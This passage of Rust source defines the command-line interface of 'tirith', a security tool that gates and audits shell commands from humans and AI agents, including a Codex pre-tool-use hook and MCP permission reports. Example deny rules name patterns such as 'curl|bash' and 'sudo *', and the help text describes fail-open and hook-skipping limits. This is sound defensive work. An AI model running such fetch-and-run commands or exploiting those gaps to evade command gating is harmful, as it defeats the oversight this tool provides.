locked MCP server. For each capability the lockfile implies (network,
process-spawn, filesystem-read-via-stdio, environment-secret, github-api,
runtime-tool-wildcard, …) the report lists which servers declare it.

Capabilities are **derived from the lockfile's structure**, not parsed
from a permissions key — the MCP lockfile schema today does not store an
explicit capabilities/permissions list per server, so this view infers
them from the transport (`url` ⇒ network, `stdio` ⇒ process-spawn) plus
heuristics over env names (`*_TOKEN`, `*_KEY`, `*_SECRET`, `GITHUB_*`,
`OPENAI_API_KEY`, …) and tool declarations (omitted ⇒ runtime-tool
wildcard). The derivation is informational and explicit: every signal is
labelled with the field it came from so an operator can correlate the
finding back to the lockfile entry.

Wildcards (a server with the `tools` key omitted, which an MCP client
treats as \"may call any runtime-exposed tool\") and unbounded
permissions surface in a separate `wildcards:` section so the operator
sees broad-trust servers at a glance.

Exit codes:
  0  the aggregation was produced (zero or more capability groups).
  1  the lockfile is missing or unreadable, or JSON output could not
     be written.
  2  usage error (none defined today; reserved).

Examples:
  tirith mcp permissions
  tirith mcp permissions --format json")]
    Permissions {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum McpPolicyAction {
    /// Scaffold a starter MCP policy from the current lockfile
    #[command(after_help = "\
Examples:
  tirith mcp policy init
  tirith mcp policy init --force
  tirith mcp policy init --format json")]
    Init {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
        /// Overwrite an existing .tirith/mcp-policy.yaml.example
        #[arg(long)]
        force: bool,
    },
}

#[derive(Subcommand)]
enum AgentAction {
    /// Check a Codex Bash PreToolUse event on stdin without running the command
    #[command(after_help = "\
Opt-in hook for POSIX shell commands. Use a trusted absolute Tirith path
in the host's Bash matcher. Installs nothing. Exits 0 with a JSON denial
or no decision (Codex's own permissions still apply). Never asks or grants
permission. A host that skips or times out the hook can still run the tool.

Warnings defer by default; TIRITH_HOOK_WARN_ACTION=deny or ask refuses.
TIRITH_FAIL_OPEN=1 defers on errors without a verdict, never on a block
or a required approval or acknowledgement.

Example hook command:
  /opt/tirith/bin/tirith agent codex-pre-tool-use")]
    CodexPreToolUse {
        /// Internal check JSON schema; this does not change the Codex response format
        #[arg(long, default_value_t = 3, value_parser = clap::value_parser!(u8).range(3..=4))]
        json_schema: u8,
        /// Deadline for reading and checking one event; set below the host timeout
        #[arg(long, default_value_t = 5000, value_parser = clap::value_parser!(u64).range(1..=5000))]
        timeout_ms: u64,
    },

    /// List recent audit-log sessions grouped by agent origin
    #[command(after_help = "\
Reads the local JSONL audit log (default: $XDG_DATA_HOME/tirith/log.jsonl)
and aggregates every `verdict` entry by its recorded `AgentOrigin`. For
each origin group it reports the entry count, last-seen timestamp, and an
Allow / Warn / Block histogram so an operator can see at a glance which
classes of caller are producing which classes of verdict.

Entries with no `agent_origin` field (pre-chunk-1 audit lines, hook
telemetry, and any audit caller that did not stamp an origin before
calling `audit::log_verdict`) land in an explicit `unknown` group rather
than being silently dropped — honesty over apparent tidiness. Origin
attribution is best-effort and improves incrementally: chunk 3 removed
the engine's bypass-path audit (previously the engine logged once
without origin, then the CLI logged again with origin — a double entry
where one was attributed and the other was not) and stamped origin on
the `check`, `paste`, `install`, `ecosystem`, MCP, and gateway audit
sites. Other audit-writing paths added in future work may still ship
without origin until they adopt the same stamping pattern; those entries
remain in the `unknown` group rather than being attributed by guess.

Exit codes:
  0  the aggregation ran (zero or more groups reported).
  1  the audit log could not be read, or the JSON output could not be
     written.
  2  usage error (none defined today; reserved).

Examples:
  tirith agent sessions
  tirith agent sessions --format json")]
    Sessions {
        /// Path to the audit log JSONL file (default: $XDG_DATA_HOME/tirith/log.jsonl)
        #[arg(long)]
        log: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Explain the agent-origin attribution chain for a session or command
    #[command(after_help = "\
Given a session ID (an exact session id from `tirith agent sessions`) or a
command substring, locates the matching `verdict` entries in the audit log
and prints the attribution chain: `AgentOrigin`, redacted command, action,
timestamps, and the rule IDs that fired.

Search is **exact on session id, substring (case-insensitive) on command**.
Up to 20 matching entries are shown. With `--format json` the structured
payload carries every match, sorted newest-first.

Exit codes:
  0  one or more entries matched.
  1  no matches, or the audit log could not be read, or the JSON output
     could not be written.

Examples:
  tirith agent explain sess-abc123
  tirith agent explain curl
  tirith agent explain claude-code --format json")]
    Explain {
        /// Session ID or command substring to search for
        session_id_or_command: String,
        /// Path to the audit log JSONL file (default: $XDG_DATA_HOME/tirith/log.jsonl)
        #[arg(long)]
        log: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Scaffold an opt-in starter agent-governance policy from observed origins
    #[command(
        name = "policy",
        after_help = "\
Examples:
  tirith agent policy init
  tirith agent policy init --force
  tirith agent policy init --format json"
    )]
    Policy {
        #[command(subcommand)]
        action: AgentPolicyAction,
    },

    /// Validate an agent-matcher and print the policy snippet to add
    #[command(after_help = "\
Validates a `(kind, tool?)` matcher pair and emits the YAML snippet to paste
into `agent_rules.allow` under `.tirith/policy.yaml` (or
`.tirith/agent-policy.yaml.example`). **Does NOT mutate the policy** — the
operator copies the printed snippet into the file they wish to edit. Since
chunk 3 made `agent_rules` a live enforcement gate (a matching `deny`
forces a Block), keeping `allow` (the print-only command) separate from
any file mutation lets the operator review and place the snippet
deliberately rather than have a CLI silently extend a policy that now
affects live verdicts.

`kind` must be one of `human` / `agent` / `mcp` / `gateway` / `ci` / `ide`.
`tool` is optional and applies only when the kind carries a caller-claimed
payload (`agent`, `mcp`, `ci`, `ide`) — a tool filter on `human` or
`gateway` matches nothing and is rejected up-front.

Exit codes:
  0  the matcher is valid; the snippet was printed.
  1  the matcher is invalid, or the JSON output could not be written.
  2  usage error (none defined today; reserved).

Examples:
  tirith agent allow --kind agent --tool claude-code
  tirith agent allow --kind mcp --tool Cursor
  tirith agent allow --kind human
  tirith agent allow --kind agent --tool claude-code --format json")]
    Allow {
        /// Origin kind: human, agent, mcp, gateway, ci, ide
        #[arg(long)]
        kind: String,
        /// Caller-claimed payload to match (tool name / client name / provider / IDE name).
        /// Optional; omit to match every origin of the given kind.
        #[arg(long)]
        tool: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Validate an agent-matcher and print the deny snippet to add
    #[command(after_help = "\
Validates a `(kind, tool?)` matcher pair and emits the YAML snippet to paste
into `agent_rules.deny` under `.tirith/policy.yaml`. A `<pattern>` positional
is also accepted and echoed back as a comment beside the snippet — it is NOT
written into the matcher itself, because the engine's `agent_rules` schema
today matches only on `(kind, name)`; per-command pattern filtering on the
agent path is a planned extension that does not yet land in
`apply_agent_rules`. The pattern serves as operator documentation: what the
deny rule is supposed to cover when the schema gains command matching.

**Does NOT mutate `.tirith/policy.yaml`** — same operator-paste discipline
that `tirith agent allow` follows: the operator copies the snippet into the
file they wish to edit so a CLI never silently extends an enforcement-active
policy. `deny` beats `allow`, so adding a matcher here forces a Block whenever
the engine's verdict applies (per the agent-governance enforcement scope
described under `tirith agent allow`).

`kind` must be one of `human` / `agent` / `mcp` / `gateway` / `ci` / `ide`.
`tool` is optional and applies only when the kind carries a caller-claimed
payload (`agent`, `mcp`, `ci`, `ide`) — a tool filter on `human` or
`gateway` matches nothing and is rejected up-front.

Exit codes:
  0  the matcher is valid; the snippet was printed.
  1  the matcher is invalid, or the JSON output could not be written.
  2  usage error (none defined today; reserved).

Examples:
  tirith agent block --kind agent --tool untrusted-tool \"curl|bash\"
  tirith agent block --kind mcp --tool sketchy-server \"*\"
  tirith agent block --kind agent --tool codex \"sudo *\"
  tirith agent block --kind agent --tool untrusted-tool \"*\" --format json")]
    Block {
        /// Origin kind: human, agent, mcp, gateway, ci, ide
        #[arg(long)]
        kind: String,
        /// Caller-claimed payload to match (tool name / client name / provider / IDE name).
        /// Optional; omit to match every origin of the given kind. Stored on
        /// the variant under the spec name `payload` though it surfaces on
        /// the command line as `--tool` for symmetry with `tirith agent allow`.
        #[arg(long = "tool")]
        payload: Option<String>,
        /// Command pattern this deny rule is conceptually scoped to. Echoed
        /// back as a YAML comment for operator documentation; not yet folded
        /// into the matcher itself (the engine schema matches only on
        /// `(kind, name)` today).
        command_pattern: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Print the current process's claimed agent origin
    #[command(after_help = "\
Resolves the current process's [`AgentOrigin`] the same way `tirith check`
does (via `tirith_core::agent_origin::resolve_cli_origin`) and prints what
the engine would attribute this caller as. Useful for shell hooks and CI
debugging: it answers \"what does tirith think I am right now?\" without
having to run a verdict-producing command and inspect the audit log.

The signal is **caller-claimed**: `TIRITH_INTEGRATION` and the CI-provider
env vars are settable by any process running as the user, so this report
identifies an honest caller's category, never authenticates a hostile one.

Exit codes:
  0  the origin was printed.
  1  the JSON output could not be written.

Examples:
  tirith agent current
  TIRITH_INTEGRATION=claude-code tirith agent current
  tirith agent current --format json")]
    Current {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum AgentPolicyAction {
    /// Scaffold .tirith/agent-policy.yaml.example from observed audit-log origins
    #[command(after_help = "\
Reads the local audit log, collects every distinct `AgentOrigin` it has
recorded, and writes `.tirith/agent-policy.yaml.example` listing every
observed origin as a **commented-out** entry under `agent_rules.allow`.
The operator reviews the scaffold, uncomments the entries they intend to
declare, and merges them into `.tirith/policy.yaml` themselves.

Commented-out by design — importing the example must NEVER silently widen
trust. Mirrors the `tirith mcp policy init` convention.

Determinism: server / kind groups are sorted (kind, then payload), so two
runs against the same audit log produce a byte-identical scaffold.

Exit codes:
  0  the example was written (a missing or empty audit log still writes a
     header-only template so the operator has a starting point).
  1  the repo root could not be determined, the example file already
     exists without `--force`, the audit log is unreadable, or the file
     could not be written.

Examples:
  tirith agent policy init
  tirith agent policy init --force
  tirith agent policy init --format json")]
    Init {
        /// Path to the audit log JSONL file (default: $XDG_DATA_HOME/tirith/log.jsonl)
        #[arg(long)]
        log: Option<String>,
        /// Overwrite an existing .tirith/agent-policy.yaml.example
        #[arg(long)]
        force: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum ThreatDbAction {
    /// Download or update the threat intelligence database
    #[command(after_help = "\
Examples:
  tirith threat-db update
  tirith threat-db update --force")]
    Update {
        /// Force re-download even if up to date (bypasses rollback protection)
        #[arg(long)]
        force: bool,

        /// Run as a background update process (used internally by auto-update)
        #[arg(long, hide = true)]
        background: bool,
    },
    /// Finish package lookups that a check had no time for (used internally)
    #[command(hide = true)]
    FinishLookups,
    /// Show threat DB status, age, and entry counts
    #[command(after_help = "\
Examples:
  tirith threat-db status
  tirith threat-db status --format json")]
    Status {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Explain what the threat DB knows about a domain, package, or IP
    #[command(after_help = "\
Examples:
  tirith threat-db explain react
  tirith threat-db explain npm:left-pad
  tirith threat-db explain example.com
  tirith threat-db explain 203.0.113.50 --format json")]
    Explain {
        /// Indicator to look up: a domain, a package name (optionally
        /// `ecosystem:name` or `name@version`), or an IPv4 address.
        indicator: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// List the threat-intelligence sources the DB is built from
    #[command(after_help = "\
Examples:
  tirith threat-db sources
  tirith threat-db sources --format json")]
    Sources {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Report threat DB health: install, signature, staleness, counts
    #[command(after_help = "\
Examples:
  tirith threat-db health
  tirith threat-db health --format json")]
    Health {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Summarize what changed in the DB since a given version or date
    #[command(after_help = "\
Examples:
  tirith threat-db diff --since 42
  tirith threat-db diff --since 2026-01-15
  tirith threat-db diff --since 2026-01-15 --format json")]
    Diff {
        /// Compare against this point: a DB version number (build sequence)
        /// or an ISO date (YYYY-MM-DD).
        #[arg(long)]
        since: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

/// Process entry point. tirith's real logic runs in [`run`], on a thread with
/// an explicit 16 MiB stack: `clap` builds and parses tirith's large command
/// tree at startup, which is stack-heavy, and Windows' ~1 MiB default
/// main-thread stack is insufficient for the current tree. The explicit size
/// avoids the currently observed overflow on platforms with small defaults;
/// future CLI growth may require retuning.
fn main() {
    // Internal capsule launcher (`tirith __capsule-child ...`, Stack E unit E2)
    // must run while the process is single-threaded: seccomp filters only the
    // calling thread and Landlock is incompatible with thread-sync, so containment
    // has to be applied before any worker thread exists. Intercept it HERE, before
    // the `tirith-main` worker spawn below, and handle it on the genuinely
    // single-threaded main thread. `run_on_main_thread` never returns on success
    // (it `execve`s the contained target) and exits non-zero on failure; it never
    // falls through to running the target uncontained.
    let raw_args: Vec<std::ffi::OsString> = std::env::args_os().collect();
    if cli::capsule_child::is_invocation(&raw_args) {
        cli::capsule_child::run_on_main_thread(&raw_args);
    }

    let handle = std::thread::Builder::new()
        .name("tirith-main".to_string())
        .stack_size(16 * 1024 * 1024)
        .spawn(move || run(raw_args))
        .expect("failed to spawn tirith main thread");
    if handle.join().is_err() {
        // `run` panicked (hook already reported it); exit 101 without re-panicking.
        std::process::exit(101);
    }
}

fn run_shell(command: ShellCommands) -> i32 {
    match command {
        ShellCommands::ShellVerificationInternal {
            action,
            id,
            channel,
        } => cli::shell_verification::run(&action, id.as_deref(), channel.into()),
        ShellCommands::ExecutionReceiptInternal { action } => match action {
            ExecutionReceiptAction::Capability { new_session, .. } => {
                cli::check::receipt_capability(new_session)
            }
            ExecutionReceiptAction::Register { family, shell_pid } => {
                cli::check::register_receipt_instance(shell_pid, family.into())
            }
            ExecutionReceiptAction::NewInstance => cli::check::new_receipt_instance(),
            ExecutionReceiptAction::Arm {
                channel,
                approval,
                warn_acknowledged,
            } => cli::check::arm_receipt(
                channel.into(),
                approval.map(tirith_core::execution_state::ShellApprovalOutcome::from),
                warn_acknowledged,
            ),
            ExecutionReceiptAction::Consume { channel, cwd } => {
                cli::check::consume_receipt(channel.into(), cwd.as_deref())
            }
            ExecutionReceiptAction::Reconcile { channel, cwd } => {
                cli::check::reconcile_receipt(channel.into(), cwd.as_deref())
            }
            ExecutionReceiptAction::Discard { channel, cwd } => {
                cli::check::discard_receipt(channel.into(), cwd.as_deref())
            }
            ExecutionReceiptAction::Acknowledge { channel: _ } => {
                cli::check::acknowledge_receipt_compat()
            }
        },
        ShellCommands::SessionIdInternal => {
            println!("{}", tirith_core::session::new_session_id());
            0
        }
        ShellCommands::HookPresenceInternal { family, shell_pid } => {
            cli::hook_freshness::register_presence(family.into(), shell_pid)
        }
        ShellCommands::Daemon { action } => match action {
            DaemonAction::Start { detach } => cli::daemon::start(detach),
            DaemonAction::Stop => cli::daemon::stop(),
            DaemonAction::Status => cli::daemon::status(),
        },

        ShellCommands::Check {
            shell,
            format,
            json,
            json_schema,
            non_interactive,
            interactive,
            no_interactive_comments,
            approval_check,
            execution_receipt,
            strict_warn,
            no_daemon,
            warn_only,
            defer,
            offline,
            suggest_safe_command,
            card,
            cmd,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            if json_schema.is_some() && !json {
                eprintln!("tirith check: --json-schema requires --format json or --json");
                std::process::exit(2);
            }
            let shell_type = match shell.parse::<tirith_core::tokenize::ShellType>() {
                Ok(shell_type) => shell_type,
                Err(_) => {
                    if json {
                        let reason = format!("unknown shell '{shell}'");
                        let error = serde_json::json!({ "error": reason });
                        if serde_json::to_writer(std::io::stdout().lock(), &error).is_err() {
                            eprintln!("tirith: failed to write JSON output");
                        } else {
                            println!();
                        }
                    } else {
                        let shell = cli::sanitize_for_human_output(&shell, false);
                        eprintln!("tirith check: unknown shell '{shell}'");
                    }
                    std::process::exit(2);
                }
            };
            match cli::reconstruct_shell_command(&cmd, shell_type) {
                Ok(command) => cli::check::Request {
                    cmd: command,
                    shell_type,
                    json_schema: json.then_some(json_schema.unwrap_or(3)),
                    interactive: if interactive {
                        Some(true)
                    } else {
                        non_interactive.then_some(false)
                    },
                    interactive_comments: cli::interactive_comments_reading(
                        no_interactive_comments,
                    ),
                    approval_check,
                    execution_receipt: execution_receipt.map(Into::into),
                    strict_warn,
                    no_daemon,
                    warn_only,
                    defer,
                    offline,
                    suggest_safe_command,
                    card,
                }
                .run(),
                Err(reason) => {
                    if json {
                        let error = serde_json::json!({ "error": reason });
                        if serde_json::to_writer(std::io::stdout().lock(), &error).is_err() {
                            eprintln!("tirith: failed to write JSON output");
                        } else {
                            println!();
                        }
                    } else {
                        eprintln!("tirith check: {reason}");
                    }
                    2
                }
            }
        }
    }
}

fn run(raw_args: Vec<std::ffi::OsString>) {
    // Reset SIGPIPE to default so piping to head/grep exits cleanly instead of panicking.
    #[cfg(unix)]
    unsafe {
        libc::signal(libc::SIGPIPE, libc::SIG_DFL);
    }

    // Consume exactly the OS arguments inspected above, including argv[0].
    let cli = parse_cli(raw_args);
    cli::init_quiet(cli.quiet);
    cli::audit_health::install_sink();

    let exit_code = match cli.command {
        Commands::Review { paths, json } => cli::project_review::run(paths, json),
        Commands::Shell(command) => run_shell(command),
        Commands::Paste {
            shell,
            format,
            json,
            non_interactive,
            interactive,
            no_interactive_comments,
            html,
            with_source,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::paste::run(
                &shell,
                json,
                non_interactive,
                interactive,
                cli::interactive_comments_reading(no_interactive_comments),
                html.as_deref(),
                with_source,
            )
        }

        #[cfg(unix)]
        Commands::Run {
            url,
            no_exec,
            capsule,
            interpreter,
            script_stdin,
            interpreter_arg,
            format,
            json,
            sha256,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            debug_assert_eq!(script_stdin, interpreter.is_some());
            debug_assert!(interpreter.is_some() || interpreter_arg.is_empty());
            let requested_pipe_invocation =
                interpreter.map(|interpreter| tirith_core::runner::RequestedPipeInvocation {
                    interpreter,
                    args: interpreter_arg,
                });
            cli::run::run(
                &url,
                no_exec,
                json,
                capsule,
                requested_pipe_invocation,
                sha256,
            )
        }

        Commands::Install {
            source,
            args,
            online,
            offline,
            format,
            json,
            yes,
            no_exec,
            sha256,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::install::run(source, &args, online, offline, json, yes, no_exec, sha256)
        }

        Commands::Pkg {
            action:
                PkgAction::Inspect {
                    artifacts,
                    ecosystem,
                    format,
                    json,
                },
        } => {
            let (format, _, _) = HumanJsonSarifFormat::resolve(format, json, false);
            let format = match format {
                HumanJsonSarifFormat::Human => cli::npm_artifact::Format::Human,
                HumanJsonSarifFormat::Json => cli::npm_artifact::Format::Json,
                HumanJsonSarifFormat::Sarif => cli::npm_artifact::Format::Sarif,
            };
            cli::package::inspect_local_artifacts(
                &artifacts,
                format,
                ecosystem.map(LocalArtifactEcosystem::into_core),
            )
        }
        Commands::Pkg {
            action:
                PkgAction::Graph {
                    wheels,
                    installed,
                    dot,
                    format,
                    json,
                },
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            let graph_format = cli::provenance::GraphFormat::resolve(json, dot);
            let target = match installed {
                Some(env) => cli::provenance::GraphTarget::InstalledEnv(env),
                None => cli::provenance::GraphTarget::Wheels(wheels),
            };
            cli::provenance::run(target, graph_format)
        }
        Commands::Pkg {
            action:
                PkgAction::Diff {
                    old,
                    new,
                    ecosystem,
                    format,
                    json,
                },
        } => {
            let (format, _, _) = HumanJsonSarifFormat::resolve(format, json, false);
            let format = match format {
                HumanJsonSarifFormat::Human => cli::npm_artifact::Format::Human,
                HumanJsonSarifFormat::Json => cli::npm_artifact::Format::Json,
                HumanJsonSarifFormat::Sarif => cli::npm_artifact::Format::Sarif,
            };
            cli::package::diff_local_artifacts(
                &old,
                &new,
                format,
                ecosystem.map(LocalArtifactEcosystem::into_core),
            )
        }
        Commands::Pkg {
            action:
                PkgAction::Attest {
                    wheel,
                    format,
                    json,
                },
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::pypi_integrity::run(&wheel, json)
        }
        Commands::Pkg {
            action:
                PkgAction::AttestNpm {
                    project,
                    out,
                    require_provenance,
                    format,
                    json,
                },
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::npm_integrity::run(cli::npm_integrity::AttestNpmArgs {
                project,
                out,
                require_provenance,
                json,
            })
        }
        Commands::Pkg { action } => {
            let pkg_action = match action {
                // `--target` (and install's `--yes` / `--allow-degraded`) stay
                // accepted for compatibility; both commands refuse before any
                // target or confirmation is consulted.
                PkgAction::Approve {
                    ecosystem,
                    requirements,
                    target: _,
                    index_url,
                    artifact_origin,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::pkg::PkgAction::Approve {
                        ecosystem: ecosystem.into_core(),
                        requirements,
                        index_url,
                        artifact_origin,
                        json,
                    }
                }
                PkgAction::Install {
                    ecosystem,
                    requirements,
                    target: _,
                    index_url,
                    artifact_origin,
                    yes: _,
                    allow_degraded: _,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::pkg::PkgAction::Install {
                        ecosystem: ecosystem.into_core(),
                        requirements,
                        index_url,
                        artifact_origin,
                        json,
                    }
                }
                PkgAction::VerifyEnv {
                    target,
                    packages,
                    format,
                    json,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::pkg::PkgAction::VerifyEnv {
                        target,
                        packages,
                        json,
                    }
                }
                PkgAction::TrustTool { path, format, json } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::pkg::PkgAction::TrustTool { path, json }
                }
                PkgAction::Receipt { query } => {
                    let (which, json, display_json) = match query {
                        PkgReceiptQuery::List { format, json } => {
                            let (json, display_json) = ArtifactReceiptFormat::resolve(format, json);
                            (cli::pkg::ReceiptQuery::List, json, display_json)
                        }
                        PkgReceiptQuery::Last { format, json } => {
                            let (json, display_json) = ArtifactReceiptFormat::resolve(format, json);
                            (cli::pkg::ReceiptQuery::Last, json, display_json)
                        }
                        PkgReceiptQuery::Show {
                            receipt_id,
                            format,
                            json,
                        } => {
                            let (json, display_json) = ArtifactReceiptFormat::resolve(format, json);
                            (cli::pkg::ReceiptQuery::Show(receipt_id), json, display_json)
                        }
                    };
                    cli::pkg::PkgAction::Receipt {
                        which,
                        json,
                        display_json,
                    }
                }
                // `Graph` is handled by the earlier `Commands::Pkg { action:
                // PkgAction::Graph { .. } }` arm (it returns its own exit code
                // through `cli::provenance::run`), so it can never reach this inner
                // match.
                PkgAction::Graph { .. } => unreachable!("pkg graph handled above"),
                PkgAction::Inspect { .. } => unreachable!("pkg inspect handled above"),
                // `Diff` is likewise handled by its own earlier arm (it returns the
                // release-differential verdict's exit code through
                // `cli::provenance::run_diff`), so it never reaches here.
                PkgAction::Diff { .. } => unreachable!("pkg diff handled above"),
                // `Attest` is handled by its own earlier arm (it returns its own
                // exit code through `cli::pypi_integrity::run`), so it never reaches
                // here.
                PkgAction::Attest { .. } => unreachable!("pkg attest handled above"),
                // `AttestNpm` likewise returns its own exit code through
                // `cli::npm_integrity::run` in an earlier arm, so it never
                // reaches here.
                PkgAction::AttestNpm { .. } => unreachable!("pkg attest-npm handled above"),
            };
            cli::pkg::run(pkg_action)
        }

        Commands::Lab {
            filter,
            non_interactive,
            score,
            format,
            json,
        } => {
            let (_, want_json) = HumanJsonFormat::resolve(format, json);
            // Gate interactivity on both stdout (don't write prompts into a
            // pipe) and stdin (don't block on a closed/redirected stdin).
            let interactive = !non_interactive
                && !want_json
                && is_terminal::is_terminal(std::io::stdout())
                && is_terminal::is_terminal(std::io::stdin());
            cli::lab::run(interactive, filter.as_deref(), want_json, score)
        }

        Commands::Task { action } => match action {
            TaskAction::Check {
                file,
                adapter,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::task::run(file.as_deref(), adapter.as_deref(), json)
            }
        },

        Commands::Attest { action } => match action {
            AttestAction::Build {
                source,
                output,
                execution_receipt,
                out,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::attest::build(cli::attest::BuildArgs {
                    source,
                    output,
                    execution_receipt,
                    out,
                    json,
                })
            }
            AttestAction::VerifyBuild {
                receipt,
                source,
                output,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::attest::verify_build(cli::attest::VerifyBuildArgs {
                    receipt,
                    source,
                    output,
                    json,
                })
            }
            AttestAction::Deployment {
                build_receipt,
                base_url,
                route_map,
                out,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::attest::deployment(cli::attest::DeploymentArgs {
                    build_receipt,
                    base_url,
                    route_map,
                    out,
                    json,
                })
            }
            AttestAction::VerifyDeployment {
                receipt,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::attest::verify_deployment(cli::attest::VerifyDeploymentArgs { receipt, json })
            }
        },

        Commands::Capsule { action } => match action {
            CapsuleAction::Run {
                preset,
                project,
                receipt,
                format,
                json,
                argv,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::capsule_run::run(&preset, &project, receipt.as_deref(), &argv, json)
            }
        },

        Commands::Score {
            url,
            explain,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::score::run(&url, json, explain)
        }

        Commands::Diff { url, format, json } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::diff::run(&url, json)
        }

        Commands::Explain {
            rule,
            list,
            category,
            finding,
            fix,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::explain::run(
                rule.as_deref(),
                list,
                category.as_deref(),
                finding.as_deref(),
                fix,
                json,
            )
        }

        Commands::Why { format, json } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            cli::why::run(json)
        }

        Commands::Scan {
            path,
            file,
            stdin,
            ci,
            fail_on,
            format,
            json,
            sarif,
            ignore,
            include,
            exclude,
            profile,
        } => {
            let (_, json, sarif) = HumanJsonSarifFormat::resolve(format, json, sarif);
            cli::scan::run(
                path.as_deref(),
                file.as_deref(),
                stdin,
                ci,
                &fail_on,
                json,
                sarif,
                &ignore,
                &include,
                &exclude,
                profile.as_deref(),
            )
        }

        #[cfg(unix)]
        Commands::Fetch {
            url,
            save,
            sha256,
            format,
            json,
        } => {
            let (_, json) = HumanJsonFormat::resolve(format, json);
            match save {
                Some(path) => cli::fetch::save(&url, &path, sha256, json),
                None => cli::fetch::run(&url, json),
            }
        }

        Commands::Fix {
            shell,
            non_interactive,
            json,
            command,
        } => cli::fix::run(&command, &shell, non_interactive, json),

        Commands::McpServer {
            sanitize_tool_output: _,
            unsafe_unsanitized_tool_output,
        } => cli::mcp_server::run(!unsafe_unsanitized_tool_output),

        Commands::Mcp { action } => match action {
            McpAction::Lock {
                allow_incomplete_configs,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::mcp::lock(json, allow_incomplete_configs)
            }
            McpAction::Verify { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::mcp::verify(json)
            }
            McpAction::Diff { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::mcp::diff(json)
            }
            McpAction::Policy { action } => match action {
                McpPolicyAction::Init {
                    format,
                    json,
                    force,
                } => {
                    let (_, json) = HumanJsonFormat::resolve(format, json);
                    cli::mcp::policy_init(json, force)
                }
            },
            McpAction::Explain {
                server,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::mcp::explain(&server, json)
            }
            McpAction::Permissions { format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::mcp::permissions(json)
            }
        },

        Commands::Agent { action } => match action {
            AgentAction::CodexPreToolUse {
                json_schema,
                timeout_ms,
            } => cli::agent::codex::run(json_schema, std::time::Duration::from_millis(timeout_ms)),
            AgentAction::Sessions { log, format, json } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::agent::sessions(log.as_deref(), json)
            }
            AgentAction::Explain {
                session_id_or_command,
                log,
                format,
                json,
            } => {
                let (_, json) = HumanJsonFormat::resolve(format, json);
                cli::agent::explain(&session_id_or_command, log.as_deref(), json)
            }
